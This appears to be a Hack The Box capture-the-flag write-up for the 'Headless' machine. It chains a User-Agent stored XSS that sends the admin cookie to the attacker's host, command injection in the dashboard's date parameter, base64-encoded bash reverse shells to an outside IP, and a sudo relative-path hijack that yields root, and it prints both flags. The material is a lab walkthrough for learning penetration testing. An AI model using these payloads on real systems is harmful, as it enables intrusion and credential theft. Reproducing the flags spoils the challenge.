# 🐧 Headless — HTB

![OS](https://img.shields.io/badge/OS-Linux-FCC624?style=flat-square&logo=linux&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=flat-square)
![Platform](https://img.shields.io/badge/HackTheBox-Machine-9FEF00?style=flat-square&logo=hackthebox&logoColor=black)

> **TL;DR** — A Werkzeug/Flask app on port 5000 has a contact form whose `User-Agent` header is reflected unencoded into the admin dashboard — a **stored XSS**. A payload fired through it exfiltrates the admin's `is_admin` cookie, unlocking `/dashboard`. The dashboard's `date` parameter is passed to a shell unsanitised (**command injection**), giving a reverse shell as `dvir`. `sudo -l` shows `dvir` can run `/usr/bin/syscheck` as root; the script calls `initdb.sh` by **relative path**, so dropping a malicious `initdb.sh` in the working directory and running `syscheck` from there yields a **root** shell.

**Tags:** `stored XSS` · `cookie theft` · `User-Agent injection` · `ffuf` · `command injection` · `reverse shell` · `sudo` · `relative path hijack` · `privilege escalation`

---

## 1. Which is the highest open TCP port on the target machine?

Start with a full-range service scan:

```bash
nmap -sV -p- 10.129.103.60
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
5000/tcp open  http    Werkzeug httpd 2.2.2 (Python 3.11.2)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

SSH and a Werkzeug (Flask) web app — the highest open port is the web app.

> **Answer:** `5000`

## 2. What is the title of the page that comes up if the site detects an attack in the contact support form?

The site exposes a **Contact Support** form. I started by dropping a simple `<script>alert(...)</script>` into every field:

![XSS payloads in each contact form field](image.png)

The server flags the submission and returns a block page:

![Hacking Attempt Detected page](image-1.png)

> **Answer:** `Hacking Attempt Detected`

## 3. What is the name of the cookie that is set for a logged in user on the site?

The block page (and the browser) shows a single cookie being set — `is_admin`.

> **Answer:** `is_admin`

## 4. What is the relative url of the page on Headless that requires authorization to access?

Fuzz for hidden paths:

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt \
     -u http://10.129.103.60:5000/FUZZ
```

```
support     [Status: 200, Size: 2363, Words: 836, Lines: 93]
dashboard   [Status: 500, Size: 265,  Words: 33,  Lines: 6]
```

`/dashboard` exists but returns an error/authorization failure for an unprivileged session:

![/dashboard returns Unauthorized](image-3.png)

> **Answer:** `dashboard`

## 5. What is the parameter name on POST requests to /dashboard that has a vulnerability in it?

Back to the contact form: inspecting the "attack detected" response shows the server reflects several request headers back verbatim. The **`User-Agent`** header is reflected without any encoding — an injection point:

![User-Agent reflected unencoded in the response](image-2.png)

I started a listener to catch the stolen cookie:

```bash
python3 -m http.server 8000
```

…and set the `User-Agent` to a payload that beacons `document.cookie` back to me:

```html
<script>document.location='http://10.10.14.229:8000/?c='+document.cookie</script>
```

![Submitting the cookie-stealing payload via User-Agent](image-4.png)

When an admin reviews the report, their browser executes the script and the admin cookie lands in my server logs:

```
10.129.103.60 - - [29/Nov/2026 16:59:59] "GET /?c=is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0 HTTP/1.1" 200 -
```

Setting that `is_admin` cookie in my browser unlocks the **Administrator Dashboard**:

![Administrator Dashboard reached with the stolen cookie](image-5.png)

The dashboard generates a report from a `date` field. Appending `;id;` to the **`date`** parameter runs the command — command injection:

![Command injection via the date parameter](image-6.png)

![id output returned in the dashboard](image-7.png)

> **Answer:** `date`

## 6. What is the name of the user that the web application is running as?

The injected `id` output shows the web app runs as:

```
uid=1000(dvir) gid=1000(dvir) groups=1000(dvir),100(users)
```

> **Answer:** `dvir`

## 7. Submit the flag located in the dvir user's home directory.

Inject a `cat` of the user flag through the same parameter:

```
date=2023-09-15;cat /home/dvir/user.txt;
```

> **Answer:** `ab17dde93f5ece74eb94f92b2fdac2b8`

## 8. What is the full path to the script that dvir can run as any user without a password?

First I upgraded command injection into an interactive shell. Base64-encode the reverse shell to avoid mangling special characters:

```bash
echo "bash -i >& /dev/tcp/10.10.14.229/4444 0>&1" | base64
# YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4yMjkvNDQ0NCAwPiYxCg==
```

Fire it through the `date` parameter (the `+` is URL-encoded as `%2b`):

```
date=2023-09-15;echo YmFzaCAtaSA%2bJiAvZGV2L3RjcC8xMC4xMC4xNC4yMjkvNDQ0NCAwPiYxCg==|base64 -d|bash
```

Catch the shell and stabilise it:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
# Enter, Enter
export TERM=xterm
```

Then check sudo rights:

```bash
sudo -l
```

```
User dvir may run the following commands on headless:
    (ALL) NOPASSWD: /usr/bin/syscheck
```

> **Answer:** `/usr/bin/syscheck`

## 9. `syscheck` calls other scripts to collect output. What is the name of the script that is called with a relative path?

Reading `/usr/bin/syscheck`:

```bash
#!/bin/bash

if [ "$EUID" -ne 0 ]; then
  exit 1
fi

last_modified_time=$(/usr/bin/find /boot -name 'vmlinuz*' -exec stat -c %Y {} + | /usr/bin/sort -n | /usr/bin/tail -n 1)
formatted_time=$(/usr/bin/date -d "@$last_modified_time" +"%d/%m/%Y %H:%M")
/usr/bin/echo "Last Kernel Modification Time: $formatted_time"

disk_space=$(/usr/bin/df -h / | /usr/bin/awk 'NR==2 {print $4}')
/usr/bin/echo "Available disk space: $disk_space"

load_average=$(/usr/bin/uptime | /usr/bin/awk -F'load average:' '{print $2}')
/usr/bin/echo "System load average: $load_average"

if ! /usr/bin/pgrep -x "initdb.sh" &>/dev/null; then
  /usr/bin/echo "Database service is not running. Starting it..."
  ./initdb.sh 2>/dev/null
else
  /usr/bin/echo "Database service is running."
fi

exit 0
```

Every binary is called by absolute path **except** `./initdb.sh`, which is invoked relative to the current working directory.

> **Answer:** `initdb.sh`

## 10. Submit the flag located in the root user's home directory.

Since `syscheck` runs as root and launches `./initdb.sh` from the current directory, I plant my own `initdb.sh` in a writable location and run `syscheck` from there:

```bash
cd /tmp
echo '#!/bin/bash' > initdb.sh
echo 'bash -i >& /dev/tcp/10.10.14.229/5555 0>&1' >> initdb.sh
chmod +x initdb.sh
sudo /usr/bin/syscheck
```

The root-owned script executes my `initdb.sh`, giving a reverse shell as root on my second listener:

```
root@headless:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
root@headless:/tmp# cat /root/root.txt
5b3e53ac49aa0f8a0cd439da7bdb220a
```

> **Answer:** `5b3e53ac49aa0f8a0cd439da7bdb220a`

---

## 🏁 Flags

| Flag | Value |
|---|---|
| **User** (`/home/dvir/user.txt`) | `ab17dde93f5ece74eb94f92b2fdac2b8` |
| **Root** (`/root/root.txt`) | `5b3e53ac49aa0f8a0cd439da7bdb220a` |
